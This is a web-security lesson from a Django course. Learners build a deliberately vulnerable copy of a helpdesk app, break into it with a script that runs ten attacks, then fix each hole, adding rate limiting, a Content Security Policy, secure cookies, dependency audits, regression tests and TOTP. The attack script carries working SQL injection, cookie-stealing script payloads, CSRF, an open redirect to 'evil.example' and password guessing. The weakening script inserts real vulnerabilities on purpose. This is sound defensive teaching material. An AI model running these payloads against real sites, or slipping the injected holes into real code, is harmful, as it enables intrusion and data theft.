---
title: "D13: Attack your own site"
group: "Part 2: Emberdesk, built to last"
summary: "Break into a weakened copy of Emberdesk in ten ways, then close each hole and keep it closed with a test."
decks: [web-dev, security-plus, pentest-plus]
---
## What you'll build

A copy of Emberdesk with ten holes in it, and a program that breaks in through each one, with nothing but an ordinary customer's account. Then you'll aim it at the real Emberdesk, add what's still missing, and make the ten attacks part of the tests.

## What you'll learn

- How the most common attacks on web applications really work
- Limits on password guesses that hold for every door
- Content Security Policy: a net below everything else
- Cookies that can't be stolen by a script or by a neighbouring site
- Checking your packages for known holes
- Reading `check --deploy`, and what it can't see

> [!WARNING]
> **Only attack what's yours.** Everything in this lesson runs on your own machine, against your own copy. Trying it on somebody else's site is a crime in most countries, even if you only look and even if you mean well. Companies that want to be tested say so, and write down the rules.

## Why attack at all?

You've been careful since D0. But "I was careful" is what everyone said whose data is for sale today. A lock is good when somebody has tried to open it. You know the plans of this house, so you're the best burglar it can get.

## Step 1: a weak copy

`weaken.py`, next to `manage.py`. It copies the project and makes one small change for each hole:

```python
"""Make a copy of this project with ten holes in it, next to this folder. Never put it on a server."""

import shutil
import sys
from pathlib import Path

HERE = Path(__file__).resolve().parent
THERE = HERE.with_name("emberdesk-weak")
HOLES = [
    (
        "desk/mixins.py",
        "Ticket.objects.visible_to(self.request.user)",
        "Ticket.objects.all()",
    ),
    (
        "desk/views.py",
        "return super().get_queryset().unfinished()",
        """tickets = Ticket.objects.filter(requester=self.request.user)
        if q := self.request.GET.get("q"):
            sql = "SELECT * FROM desk_ticket WHERE requester_id = %d AND (title ILIKE '%%%%%s%%%%')"
            return list(Ticket.objects.raw(sql % (self.request.user.pk, q)))
        return tickets""",
    ),
    (
        "desk/models.py",
        "return self if user.is_agent else self.filter(internal=False)",
        "return self",
    ),
    (
        "desk/views.py",
        "if not request.user.is_agent:\n        raise PermissionDenied",
        "pass",
    ),
    (
        "desk/templates/desk/ticket_detail.html",
        "{{ reply.text|linebreaks }}",
        "{{ reply.text|safe }}",
    ),
    (
        "desk/files.py",
        "        kind = what_is_it(file.read())",
        "        return file\n        kind = what_is_it(file.read())",
    ),
    (
        "desk/views.py",
        "as_attachment=found.kind not in IMAGES",
        "as_attachment=False",
    ),
    (
        "config/settings.py",
        '    "django.middleware.csrf.CsrfViewMiddleware",\n',
        "",
    ),
    (
        "config/urls.py",
        "urlpatterns = [",
        """from django.contrib.auth.views import LoginView  # noqa: E402

LoginView.get_redirect_url = lambda self: self.request.POST.get("next") or self.request.GET.get("next", "")

urlpatterns = [""",
    ),
    (
        "config/settings.py",
        '    "django.middleware.clickjacking.XFrameOptionsMiddleware",\n',
        "",
    ),
    (
        "config/settings.py",
        '    "django.middleware.csp.ContentSecurityPolicyMiddleware",\n',
        "",
    ),
    (
        "config/settings.py",
        "accounts.backend.LimitedBackend",
        "django.contrib.auth.backends.ModelBackend",
    ),
    (
        "config/settings.py",
        "INSTALLED_APPS = [",
        'DATABASES["default"]["NAME"] = "emberdesk_weak"\n\nINSTALLED_APPS = [',
    ),
]


def main():
    if THERE.exists():
        sys.exit(f"{THERE} is there already. Delete it first.")
    shutil.copytree(
        HERE, THERE, ignore=shutil.ignore_patterns(".venv", ".git", "private-files", "__pycache__")
    )
    for name, good, bad in HOLES:
        file = THERE / name
        text = file.read_text(encoding="utf-8")
        if good not in text:
            sys.exit(f"{name} has no {good!r}")
        file.write_text(text.replace(good, bad, 1), encoding="utf-8")
    print(f"Ten holes in {THERE}")


if __name__ == "__main__":
    main()
```

Look at how small they are. A missing line, `safe` in place of `linebreaks`, `all()` in place of `visible_to(...)`. None of them looks like a break-in, and none of them causes an error. Every one has been found on sites that you know.

The attacker needs somebody to attack. `desk/management/commands/practice_people.py`:

```python
from django.conf import settings
from django.contrib.auth import get_user_model
from django.core.management.base import BaseCommand, CommandError

from desk import steps
from desk.models import Ticket

PASSWORD = "ember-in-the-dark"  # noqa: S105
ADAS_PASSWORD = "Summer2026!!"  # noqa: S105


def make_people():
    """Eve, whose account the attacker has, and Ada and Grace, who are attacked."""
    make = get_user_model().objects.create_user
    ada = make("ada@example.org", ADAS_PASSWORD, name="Ada")
    grace = make("grace@example.org", PASSWORD, name="Grace", is_agent=True)
    eve = make("eve@example.org", PASSWORD, name="Eve")
    steps.send(Ticket(title="Salary letter", description="I got somebody else's letter.", requester=ada))
    ticket = steps.send(Ticket(title="My badge", description="It doesn't open the door.", requester=eve))
    steps.reply(ticket.pk, "Please ask security about her first.", by=grace, internal=True)


class Command(BaseCommand):
    help = "Make the people that attack.py needs. Only for a practice site."

    def handle(self, **options):
        if not settings.DEBUG:
            raise CommandError("Known passwords on a real site? No.")
        make_people()
```

It has passwords in it that everyone can read, so it refuses to run on a real site.

```bash
uv run manage.py practice_people
uv run weaken.py
docker compose exec db createdb -U emberdesk emberdesk_weak
cd ../emberdesk-weak
uv run manage.py migrate
uv run manage.py practice_people
uv run manage.py runserver 8001
```

## Step 2: be Eve

Do these by hand first, in the browser. Sign in at `http://127.0.0.1:8001` as `eve@example.org` with the password `ember-in-the-dark`.

**Count up.** Eve's ticket has the address `/tickets/2/`. What's at `/tickets/1/`? It's Ada's. Being signed in was enough. This is number one in the OWASP Top 10, the list of the most common holes, and it needs no tools at all.

**Talk to the database.** The weak copy has a search. Open this address:

```text
http://127.0.0.1:8001/?q=x') OR 1=1 --
```

The search puts the text straight into an SQL question. With Eve's text in it, the question becomes:

```sql
SELECT * FROM desk_ticket WHERE requester_id = 3 AND (title ILIKE '%x') OR 1=1 --%')
```

Her `'` ends the text and her `)` closes the bracket. `1=1` is always true, and `--` turns the rest into a comment. So the database gives her every ticket there is. This is **SQL injection**.

**Leave a script.** Reply to your own ticket with `<script>alert(document.domain)</script>`. Now imagine it's Grace who opens this ticket. The script runs in **her** browser, signed in as her, and it can do whatever she can: read all tickets, and send them somewhere. And the agent opens it because that's her job.

## Step 3: a program for all ten

You'd have to do that again after every change, and you won't. `attack.py`, next to `manage.py`, uses only what comes with Python:

```python
"""Ten attacks on a running Emberdesk, from outside, with nothing but Eve's account.

    python attack.py http://127.0.0.1:8001

Only for your own sites. Attacking somebody else's is a crime, even when it works.
"""

import re
import sys
import urllib.error
import urllib.parse
import urllib.request
from http.cookiejar import CookieJar
from uuid import uuid4

EVE = ("eve@example.org", "ember-in-the-dark")
COMMON = [
    "123456",
    "password",
    "qwerty",
    "iloveyou",
    "admin",
    "welcome",
    "monkey",
    "dragon",
    "letmein",
    "sunshine",
    "Winter2026!",
    "Spring2026!",
    "Summer2026!",
    "Summer2026!!",
    "Autumn2026!!",
]


class StayHere(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args):
        return None


class Browser:
    """Just enough of a browser: cookies, forms and files."""

    def __init__(self, site):
        self.site, self.cookies = site, CookieJar()
        self.opener = urllib.request.build_opener(StayHere, urllib.request.HTTPCookieProcessor(self.cookies))

    def open(self, path, data=None, **headers):
        """GET, or POST when there's data. Gives (status, headers, text)."""
        if data is not None:
            border = uuid4().hex
            lines = []
            for name, value in data.items():
                file = ""
                if isinstance(value, tuple):
                    file, value = f'; filename="{value[0]}"\r\nContent-Type: text/html', value[1]
                lines.append(
                    f'--{border}\r\nContent-Disposition: form-data; name="{name}"{file}\r\n\r\n{value}\r\n'
                )
            data = "".join([*lines, f"--{border}--\r\n"]).encode()
            headers["Content-Type"] = f"multipart/form-data; boundary={border}"
        request = urllib.request.Request(urllib.parse.urljoin(self.site, path), data, headers)  # noqa: S310
        try:
            with self.opener.open(request, timeout=20) as answer:
                return answer.status, answer.headers, answer.read().decode()
        except urllib.error.HTTPError as answer:
            return answer.code, answer.headers, answer.read().decode()

    def send(self, page, data, to=None):
        """Load the page with the form, and send it with its token, like an honest visitor."""
        token = re.search(r'name="csrfmiddlewaretoken" value="(\w+)"', self.open(page)[2])
        return self.open(to or page, {**data, "csrfmiddlewaretoken": token[1] if token else ""})

    def sign_in(self, email, password, then=""):
        data = {"username": email, "password": password, "next": then}
        return self.send("/accounts/login/", data)

    def new_ticket(self, title="Hello", **files):
        return self.send("/tickets/new/", {"title": title, "description": "-", **files})[1]["Location"]


def read_others_tickets(eve):
    for number in range(1, 30):
        status, _, text = eve.open(f"/tickets/{number}/")
        if status == 200 and "from Ada" in text:
            return "read Ada's ticket by counting up the address"


def ask_the_database(eve):
    text = eve.open("/?q=" + urllib.parse.quote("x') OR 1=1 --"))[2]
    if "Salary letter" in text:
        return "got everybody's tickets with a search for x') OR 1=1 --"


def read_internal_notes(eve):
    for number in range(1, 30):
        if "ask security about her" in eve.open(f"/tickets/{number}/")[2]:
            return "read what the agents say about her"


def take_a_ticket(eve):
    status, headers, _ = eve.send("/tickets/new/", {}, to="/tickets/next/")
    if status == 302:
        return f"took {headers['Location']} without being an agent"


def plant_a_script(eve):
    ticket = eve.new_ticket()
    eve.send(ticket, {"text": "<script>steal(document.cookie)</script>"})
    if "<script>steal" in eve.open(ticket)[2]:
        return "her script runs for everyone who opens the ticket"


def upload_a_page(eve):
    page = ("report.html", "<script>steal(document.cookie)</script>")
    text = eve.open(eve.new_ticket(files=page))[2]
    file = re.search(r'href="(/files/\d+/)"', text)
    if file:
        headers = eve.open(file[1])[1]
        if "html" in headers["Content-Type"] and "attachment" not in headers["Content-Disposition"]:
            return "her file is shown as a page of this site"


def forge_a_form(eve):
    status, headers, _ = eve.open(
        "/tickets/new/", {"title": "Forged", "description": "-"}, Origin="https://evil.example"
    )
    if status == 302:
        return f"another site made {headers['Location']} in a visitor's name"


def borrow_the_address(eve):
    visitor = Browser(eve.site)
    headers = visitor.sign_in(*EVE, then="https://evil.example/login")[1]
    if (headers["Location"] or "").startswith("https://evil.example"):
        return "a link to this site leads to hers, right after signing in"


def frame_the_site(eve):
    headers = eve.open("/")[1]
    policy = headers["Content-Security-Policy"] or ""
    if not headers["X-Frame-Options"] and "frame-ancestors" not in policy:
        return "the site can be hidden under a game, and clicks go to it"


def guess_a_password(eve):
    for number, password in enumerate(COMMON, 1):
        visitor = Browser(eve.site)
        if visitor.sign_in("ada@example.org", password)[0] == 302:
            return f"signed in as Ada with try {number}"


ATTACKS = [
    read_others_tickets,
    ask_the_database,
    read_internal_notes,
    take_a_ticket,
    plant_a_script,
    upload_a_page,
    forge_a_form,
    borrow_the_address,
    frame_the_site,
    guess_a_password,
]


def main(site):
    eve = Browser(site)
    if eve.sign_in(*EVE)[0] != 302:
        sys.exit("Eve can't sign in. Did you run practice_people?")
    broken = 0
    for attack in ATTACKS:
        proof = attack(eve)
        broken += bool(proof)
        print(f"{'IN  ' if proof else 'held'} {attack.__name__.replace('_', ' '):21} {proof or ''}".rstrip())
    print(f"\n{broken} of {len(ATTACKS)} attacks worked")
    return broken


if __name__ == "__main__":
    sys.exit(bool(main(sys.argv[1])))
```

`Browser` is a small browser: it keeps cookies, fills in forms and sends files. Each attack is a function that gives back **proof**, or nothing. That matters. "The page looks odd" isn't a finding. "Here's Ada's letter" is.

```text
$ uv run attack.py http://127.0.0.1:8001
IN   read others tickets   read Ada's ticket by counting up the address
IN   ask the database      got everybody's tickets with a search for x') OR 1=1 --
IN   read internal notes   read what the agents say about her
IN   take a ticket         took /tickets/1/ without being an agent
IN   plant a script        her script runs for everyone who opens the ticket
IN   upload a page         her file is shown as a page of this site
IN   forge a form          another site made /tickets/5/ in a visitor's name
IN   borrow the address    a link to this site leads to hers, right after signing in
IN   frame the site        the site can be hidden under a game, and clicks go to it
IN   guess a password      signed in as Ada with try 14

10 of 10 attacks worked
```

Ten out of ten. And here's what each hole costs:

| Attack | The hole | What closes it |
|---|---|---|
| read others' tickets | the page asks "signed in?" and not "yours?" | `visible_to` in every view (D6, D10) |
| ask the database | text glued into SQL | the ORM, or `%s` with a list of values |
| read internal notes | the template gets rows that this person mustn't see | `replies.visible_to(user)` |
| take a ticket | the button is hidden, the address isn't | a check in the view |
| plant a script | `safe` on something a person typed | Django's escaping, and `linebreaks` |
| upload a page | the sender's file type is believed | D11 |
| forge a form | no token | the CSRF middleware (D4) |
| borrow the address | `next` is followed without a look | Django's own `LoginView` |
| frame the site | nothing forbids it | `X-Frame-Options`, `frame-ancestors` |
| guess a password | as many tries as you like | step 4 |

**Frame the site** may be new to you. Eve makes a page with a game on it, and puts your site on top, invisible. The visitor thinks they click on the game. They click on "Close it".

## Step 4: guessing

Nine of these holes don't exist in your Emberdesk, because of what you did in the earlier lessons. The tenth does. Nothing stops anyone from trying passwords all night.

Where should the limit go? Emberdesk has two doors, its own sign-in page and the admin's. In D14 it gets a third. If the limit is in a page, you'll forget one. Every door asks an **authentication backend** whether the password is right, so that's where it goes. `accounts/backend.py`:

```python
import logging

from django.contrib.auth.backends import ModelBackend
from django.core.exceptions import PermissionDenied

from .limits import allowed, forget

log = logging.getLogger("emberdesk.security")


class LimitedBackend(ModelBackend):
    """Checks passwords, but not as often as somebody likes. Every door goes through here, the admin too."""

    def authenticate(self, request, username=None, password=None, **kwargs):
        email = (username or kwargs.get("email") or "").lower()[:200]
        address = request.META.get("REMOTE_ADDR", "") if request else ""
        pair = f"password:{email}:{address}"
        limits = [
            (pair, 5, 5),  # one person who forgot, or one attacker with one target
            (f"password:{address}", 50, 5),  # one attacker with many targets
            (f"password:{email}", 100, 60),  # many attackers with one target
        ]
        if not all([allowed(*limit) for limit in limits]):
            log.warning("too many passwords for %r from %s", email, address)
            raise PermissionDenied  # no other backend gets a try either
        user = super().authenticate(request, username=email, password=password)
        if user:
            forget(pair)
        else:
            log.info("wrong password for %r from %s", email, address)
        return user
```

There are three limits, because there are three ways to guess:

- Many passwords for **one** person. Five in five minutes, then that's it. The right password sets it back to zero.
- One common password for **many** people. That's called **password spraying**, and a limit for each person never notices it. So there's one for each address.
- Many computers, one target. The third limit counts for the person, wherever the tries come from. It's much higher, because otherwise Eve could lock Ada out of her own account by typing nonsense all day.

Whoever is over the limit gets the same answer as for a wrong password. That's on purpose: a guesser shouldn't know that the right one was among them.

The counting is in `accounts/limits.py`:

```python
"""How often may somebody try? Counted in the database, so that all server processes share the numbers."""

from datetime import timedelta

from django.db import connection
from django.utils import timezone

from .models import Attempts

COUNT = """
INSERT INTO accounts_attempts (key, started, number) VALUES (%s, %s, 1)
ON CONFLICT (key) DO UPDATE SET
    number = CASE WHEN accounts_attempts.started < %s THEN 1 ELSE accounts_attempts.number + 1 END,
    started = CASE WHEN accounts_attempts.started < %s THEN %s ELSE accounts_attempts.started END
RETURNING number
"""


def allowed(key, most, minutes):
    """Count one more try, and say whether it's still within the limit."""
    now = timezone.now()
    start = now - timedelta(minutes=minutes)
    with connection.cursor() as cursor:
        cursor.execute(COUNT, [key, now, start, start, now])
        return cursor.fetchone()[0] <= most


def forget(key):
    Attempts.objects.filter(key=key).delete()
```

This is one of the rare places for your own SQL. Look up, add one, save: with two requests at once, that's the race from D9, and a guesser sends a hundred at once. `INSERT … ON CONFLICT DO UPDATE` does it in one go. The values go in a list next to the SQL and never into the text. That's the difference from step 2.

At the end of `accounts/models.py`:

```python
class Attempts(models.Model):
    """Tries within a time window, for one key such as "password:ada@example.org"."""

    key = models.CharField(max_length=300, primary_key=True)
    started = models.DateTimeField(db_index=True)
    number = models.PositiveIntegerField()

    class Meta:
        verbose_name_plural = "attempts"

    def __str__(self):
        return f"{self.key}: {self.number}"
```

```bash
uv run manage.py makemigrations accounts -n attempts
uv run manage.py migrate
```

And in the settings:

```python
AUTHENTICATION_BACKENDS = ["accounts.backend.LimitedBackend"]
SESSION_COOKIE_AGE = 12 * 3600  # a working day
```

> [!PITFALL]
> `REMOTE_ADDR` is the computer that's connected to your server. Behind a proxy, that's always the proxy, and then all visitors share one limit. Many guides say: take the address from the header `X-Forwarded-For`. But anybody can send that header. Eve writes a new address into it for each try and has no limit at all. Only believe it if your own proxy sets it, and D18 shows how.

## Step 5: a net below everything

Escaping stops scripts. What if somebody writes `safe` in the wrong place next year? Then you want a second line that doesn't depend on it.

A **Content Security Policy** is a header that tells the browser what this page may do. Since version 6.0, it's built into Django. At the top of `config/settings.py`: `from django.utils.csp import CSP`, and then:

```python
SECURE_CSP = {
    "default-src": [CSP.NONE],
    "script-src": [CSP.SELF],
    "style-src": [CSP.SELF],
    "img-src": [CSP.SELF],
    "connect-src": [CSP.SELF],
    "form-action": [CSP.SELF],
    "base-uri": [CSP.NONE],
    "frame-ancestors": [CSP.NONE],
}
```

Add the middleware, right after `SecurityMiddleware`:

```python
"django.middleware.csp.ContentSecurityPolicyMiddleware",
```

It starts with "nothing", and then allows what Emberdesk needs: its own scripts, styles and pictures, `fetch` to itself, and forms to itself. The important part is what's **missing**: scripts that stand in the page. `parts.js` is a file, so it's allowed. Eve's `<script>` is in the page, so it isn't.

Try it: put the `safe` hole back into Emberdesk, with this policy on, and open Eve's ticket. Her script is in the page, and the browser won't run it. The console says:

```text
Executing inline script violates the following Content Security Policy directive 'script-src 'self''.
The action has been blocked.
```

If you add this to a site that's already in use, set `SECURE_CSP_REPORT_ONLY` first. Then the browser only complains and doesn't block anything, and you see what you'd break. For a script that really has to stand in the page, there's `CSP.NONCE`: a random word for each answer that the script tag has to repeat.

## Step 6: cookies and the rest

In the block for the real site:

```python
if not DEBUG:
    SECURE_SSL_REDIRECT = True
    SESSION_COOKIE_SECURE = True
    CSRF_COOKIE_SECURE = True
    SESSION_COOKIE_NAME = "__Host-session"
    CSRF_COOKIE_NAME = "__Host-csrf"
    SECURE_HSTS_SECONDS = 3600  # one hour at first, a year (31_536_000) once you're sure
    # These two speak for all the sites on this domain, and Emberdesk is only one of them
    SILENCED_SYSTEM_CHECKS = ["security.W005", "security.W021"]
```

A cookie whose name starts with `__Host-` gets special care from the browser. It's only accepted over HTTPS and from exactly this address. Without that, another site on your domain, such as `old-blog.example.com`, could plant its own session cookie on your visitors. Its name is the only thing that changes.

`SECURE_HSTS_SECONDS` tells browsers to use only HTTPS with you from now on. They remember it, and you can't take it back. So start with an hour, and raise it to a year when everything has worked for a few weeks. The two silenced checks extend that to **all** sites on your domain, forever. Emberdesk is only one of them, so it's not for Emberdesk to decide.

Then there's the logging, at the end of the settings:

```python
LOGGING = {
    "version": 1,
    "disable_existing_loggers": False,
    "formatters": {"line": {"format": "{asctime} {levelname} {name}: {message}", "style": "{"}},
    "handlers": {"line": {"class": "logging.StreamHandler", "formatter": "line"}},
    "loggers": {"emberdesk": {"handlers": ["line"], "level": "INFO"}},
}
```

Two lines in `backend.py` use it. (In `test_settings.py`, turn it off with `LOGGING["handlers"]["line"]["class"] = "logging.NullHandler"`, or the tests get noisy.) If nobody writes down the wrong passwords, nobody notices the ten thousand of last night. Never write down the password itself. People mistype, and then the right one is in your log, except for one letter.

## Step 7: what others wrote

Most of the code on your site isn't yours. Ask whether there are known holes in it:

```bash
uv run --with pip-audit pip-audit
```

It compares your packages with a list of published holes. Put it in `ci.yml`, as a step of its own. And let it run once a week as well, because holes are found in code that hasn't changed:

```yaml
on:
  push:
  pull_request:
  schedule:
    - cron: "0 6 * * 1"
```

When it finds something, update that package with `uv lock --upgrade-package name`, run the tests, and ship it the same day. Most sites aren't broken into through a clever new hole, but through one that has had a fix for months.

## Step 8: keep them closed

Now the real Emberdesk:

```text
$ uv run attack.py http://127.0.0.1:8000
held read others tickets
held ask the database
held read internal notes
held take a ticket
held plant a script
held upload a page
held forge a form
held borrow the address
held frame the site
held guess a password

0 of 10 attacks worked
```

And because it's a program, it can be a test. `desk/tests/test_attacks.py`:

```python
from django.test import LiveServerTestCase, override_settings

import attack
from desk.management.commands.practice_people import make_people
from desk.models import Reply, Ticket


@override_settings(ALLOWED_HOSTS=["localhost"], SESSION_COOKIE_SECURE=False, CSRF_COOKIE_SECURE=False)
class AttackTests(LiveServerTestCase):
    """attack.py against a real server that runs for these tests only."""

    def setUp(self):
        make_people()
        self.eve = attack.Browser(self.live_server_url)
        self.assertEqual(self.eve.sign_in(*attack.EVE)[0], 302)

    def test_every_attack_fails(self):
        for number in range(len(attack.ATTACKS)):
            with self.subTest(attack.ATTACKS[number].__name__):
                self.assertIsNone(attack.ATTACKS[number](self.eve))

    def test_the_attacks_really_reached_the_site(self):
        attack.plant_a_script(self.eve)
        attack.upload_a_page(self.eve)
        self.assertTrue(Reply.objects.filter(text__contains="<script>").exists())
        self.assertTrue(Ticket.objects.filter(attachments__name="report.txt").exists())
```

`LiveServerTestCase` starts a real server on a free port for the tests. So every attack goes the whole way, through every middleware, as it would from outside.

The second test is there for the reason you know from D7. If `attack.py` had a mistake and never got anywhere, all ten attacks would "fail", and you'd feel safe. So check that the script and the file did arrive.

:::answer The tests for the limits
`accounts/tests/test_limits.py`:

```python
from datetime import timedelta

from django.contrib.auth import get_user_model
from django.test import Client, TestCase
from django.urls import reverse
from django.utils import timezone

from accounts.limits import allowed
from accounts.models import Attempts


class LimitTests(TestCase):
    def setUp(self):
        self.make = get_user_model().objects.create_user
        self.make("ada@example.org", "ember-in-the-dark", name="Ada", is_staff=True)

    def sign_in(self, password, email="ada@example.org", door="login", address="192.0.2.1"):
        client = Client(REMOTE_ADDR=address)
        client.post(reverse(door), {"username": email, "password": password})
        return "_auth_user_id" in client.session

    def test_after_five_wrong_ones_even_the_right_one_is_refused(self):
        with self.assertLogs("emberdesk.security") as log:
            for _ in range(5):
                self.assertFalse(self.sign_in("wrong"))
            self.assertFalse(self.sign_in("ember-in-the-dark"))
            self.assertFalse(self.sign_in("ember-in-the-dark", email="ADA@example.org", door="admin:login"))
        self.assertIn("too many", log.output[-1])
        self.assertTrue(self.sign_in("ember-in-the-dark", address="192.0.2.2"))
        Attempts.objects.update(started=timezone.now() - timedelta(minutes=6))
        self.assertTrue(self.sign_in("ember-in-the-dark"))

    def test_the_right_one_clears_the_count(self):
        for _ in range(3):
            for _ in range(4):
                self.sign_in("wrong")
            self.assertTrue(self.sign_in("ember-in-the-dark"))

    def test_one_address_with_many_names(self):
        for number in range(50):
            self.sign_in("wrong", email=f"user{number}@example.org")
        self.assertFalse(self.sign_in("ember-in-the-dark"))

    def test_a_window_starts_again(self):
        self.assertEqual([allowed("x", 2, 1) for _ in range(3)], [True, True, False])
        Attempts.objects.update(started=timezone.now() - timedelta(minutes=2))
        self.assertTrue(allowed("x", 2, 1))
```
:::

```text
$ uv run manage.py test --noinput --settings config.test_settings
Found 62 test(s).
Creating test database for alias 'default'...
System check identified no issues (0 silenced).
..............................................................
----------------------------------------------------------------------
Ran 62 tests in 7.395s

OK
Destroying test database for alias 'default'...
```

## How it works

Look at the table of the ten holes again. They fall into three groups, and that helps with holes you haven't seen yet:

1. **Data becomes code.** Text from a visitor ends up in SQL, in HTML or in a file name, and is read as a command there. The cure is always the same: keep the two apart, or escape at the border.
2. **Nobody asked "may you?"** The site checked who you are and not what you may do, or it only hid the button. The cure: one place that knows the rules, and every view goes through it.
3. **The browser was too helpful.** It sends cookies along with a forged form, shows your site in a frame, and runs what's in the page. The cure is headers and tokens that tell it what you don't want.

What did `check --deploy` say about all this? It would have found two of the ten: the missing CSRF and frame middlewares. It reads settings and not your views. For the rest you need your own tests, and somebody who thinks like Eve.

## Practice

**1.** Close only one hole in the weak copy, the first one, and run the attack again. How many are left? Now close the second with `%s`.

:::answer
Nine, and then eight. The search, written safely:

```python
sql = "SELECT * FROM desk_ticket WHERE requester_id = %s AND title ILIKE %s"
Ticket.objects.raw(sql, [self.request.user.pk, f"%{q}%"])
```

The values travel to the database separately from the question. Whatever is in them, it's never read as SQL. And better still is `filter(title__icontains=q)`, which does the same for you.
:::

**2.** Eve knows Ada's email address and types nonsense all day. When is Ada locked out? What could you do about it?

:::answer
After 100 tries within an hour, from any address. It takes Eve one try every 36 seconds. You could leave that limit out for addresses where Ada has signed in before, and remember those with a signed cookie. Every lock against guessing can be used to lock people out. You can only choose how expensive it is.
:::

**3.** The log says `too many passwords for 'grace@example.org' from 198.51.100.7`, 40 times in an hour, at three in the morning. What do you do?

:::answer
Look whether that address has got in anywhere: any successful sign-in around that time? If there is one, end that person's sessions, set a new password, and look in the histories for what was done. If there isn't, the lock did its job. Then ask Grace whether she uses the same password elsewhere, because someone seems to think they know it.
:::

> [!PROJECT]
> **A second step.** A password can be guessed, reused or given away. Add six-digit codes from an authenticator app, for everyone who turns it on. The rule for the codes is called TOTP, and it's public: RFC 6238. It fits in about twenty lines of Python, with `hmac` and `hashlib`. Watch out for four things: the clock of a phone can be off by half a minute, a code must work only once, a million codes can be guessed if nobody counts, and whoever has only done the first step must not see any page at all.

:::hint
Take the number of 30-second steps since 1970 as eight bytes, and sign it with the secret. The standard has example values, so you can test your function before you build any pages. For "sees no page", write a middleware that comes after `LoginRequiredMiddleware`, and a mark in the session. Nobody should be locked out by just looking at the setup page: only turn it on after the first right code.
:::

:::solution Project solution
`accounts/codes.py`:

```python
"""Six digits from a shared secret and the clock: TOTP, RFC 6238."""

import base64
import hashlib
import hmac
import secrets
import time
from urllib.parse import quote

SECONDS = 30


def new_secret():
    return base64.b32encode(secrets.token_bytes(20)).decode()


def code_for(secret, step):
    digest = hmac.digest(base64.b32decode(secret), step.to_bytes(8), hashlib.sha1)
    start = digest[-1] & 15
    number = int.from_bytes(digest[start : start + 4]) & 0x7FFFFFFF
    return f"{number % 1_000_000:06}"


def find_step(secret, typed, now=None):
    """The time step this code belongs to, or None. One step early or late is fine: clocks differ."""
    current = int(time.time() if now is None else now) // SECONDS
    typed = "".join(typed.split())
    for step in (current, current - 1, current + 1):
        if hmac.compare_digest(code_for(secret, step).encode(), typed.encode()):
            return step
    return None


def link(secret, email):
    """What an authenticator app reads from a QR code."""
    return f"otpauth://totp/Emberdesk:{quote(email)}?secret={secret}&issuer=Emberdesk"
```

In `accounts/models.py`, then a migration:

```python
class SecondStep(models.Model):
    user = models.OneToOneField(User, on_delete=models.CASCADE, related_name="second_step")
    secret = models.CharField(max_length=32)
    active = models.BooleanField(default=False)
    last = models.BigIntegerField(default=0)

    def __str__(self):
        return f"second step of {self.user}"
```

`accounts/views.py`:

```python
from django import forms
from django.contrib import messages
from django.db import transaction
from django.shortcuts import redirect, render
from django.views.decorators.cache import never_cache
from django.views.decorators.http import require_http_methods

from . import codes
from .limits import allowed
from .models import SecondStep


class CodeForm(forms.Form):
    code = forms.CharField(
        label="Six digits from your app",
        max_length=10,
        widget=forms.TextInput(attrs={"inputmode": "numeric", "autocomplete": "one-time-code"}),
    )


def check(user, typed):
    """Right, and not used before? The lock is for two requests with the same code at once."""
    if not allowed(f"code:{user.pk}", 5, 5):
        return False
    with transaction.atomic():
        second = SecondStep.objects.select_for_update().get(user=user)
        step = codes.find_step(second.secret, typed)
        if step is None or step <= second.last:
            return False
        second.last, second.active = step, True
        second.save()
    return True


@never_cache
@require_http_methods(["GET", "POST"])
def second_step(request):
    second, _ = SecondStep.objects.get_or_create(user=request.user, defaults={"secret": codes.new_secret()})
    form = CodeForm(request.POST or None)
    if form.is_valid():
        if check(request.user, form.cleaned_data["code"]):
            request.session.cycle_key()
            request.session["second_step"] = True
            messages.success(request, "Signed in with both steps.")
            return redirect("desk:list")
        form.add_error("code", "That code isn't right, or it was used already. Wait for the next one.")
    context = {"form": form}
    if not second.active:
        context |= {"secret": second.secret, "link": codes.link(second.secret, request.user.email)}
    return render(request, "accounts/second_step.html", context)
```

`accounts/middleware.py`, which goes into the settings right after `LoginRequiredMiddleware`:

```python
from django.shortcuts import redirect
from django.urls import reverse

from .models import SecondStep


class SecondStepMiddleware:
    """Whoever has set up a second step sees nothing before it's done."""

    def __init__(self, get_response):
        self.get_response = get_response

    def __call__(self, request):
        user = request.user
        if (
            user.is_authenticated
            and not request.session.get("second_step")
            and request.path not in (reverse("second_step"), reverse("logout"))
            and SecondStep.objects.filter(user=user, active=True).exists()
        ):
            return redirect("second_step")
        return self.get_response(request)
```

`accounts/templates/accounts/second_step.html`:

```html
{% extends "desk/base.html" %}

{% block title %}Second step | {{ block.super }}{% endblock %}

{% block content %}
  <h1>Second step</h1>
  {% if secret %}
    <p>Add Emberdesk to your authenticator app with <a href="{{ link }}">this link</a>, or type in this key:</p>
    <pre>{{ secret }}</pre>
    <p>Then prove that it works. From then on you'll need a code each time you sign in.</p>
  {% endif %}
  <form method="post">
    {% csrf_token %}
    {{ form.as_div }}
    <button>Go on</button>
  </form>
{% endblock %}
```

And the address in `config/urls.py`, above the `include`:

```python
    path("accounts/second-step/", second_step, name="second_step"),
```

`accounts/tests/test_second_step.py`:

```python
import base64
import time

from django.contrib.auth import get_user_model
from django.test import SimpleTestCase, TestCase
from django.urls import reverse

from accounts import codes
from accounts.models import SecondStep


class CodeTests(SimpleTestCase):
    def test_the_examples_from_the_standard(self):
        secret = base64.b32encode(b"12345678901234567890").decode()
        for now, code in ((59, "287082"), (1111111109, "081804"), (2000000000, "279037")):
            with self.subTest(now):
                self.assertEqual(codes.find_step(secret, code, now), now // 30)
                self.assertIsNotNone(codes.find_step(secret, code[:3] + " " + code[3:], now + 30))
                self.assertIsNone(codes.find_step(secret, code, now + 90))

    def test_nonsense(self):
        for typed in ("", "12345", "ééé", "٣٤٥٦٧٨"):
            self.assertIsNone(codes.find_step(codes.new_secret(), typed))


class SecondStepTests(TestCase):
    def setUp(self):
        self.grace = get_user_model().objects.create_user("grace@example.org", "x", name="Grace")
        self.client.force_login(self.grace)
        self.page = reverse("second_step")
        self.client.get(self.page)
        self.second = SecondStep.objects.get()
        self.step = int(time.time()) // 30

    def enter(self, code):
        return self.client.post(self.page, {"code": code})

    def test_only_looking_at_the_page_locks_nobody_out(self):
        self.assertEqual(self.client.get(reverse("desk:list")).status_code, 200)

    def test_the_whole_way(self):
        self.assertRedirects(self.enter(codes.code_for(self.second.secret, self.step)), reverse("desk:list"))
        self.client.logout()
        self.client.force_login(self.grace)
        self.assertRedirects(self.client.get(reverse("desk:list")), self.page)
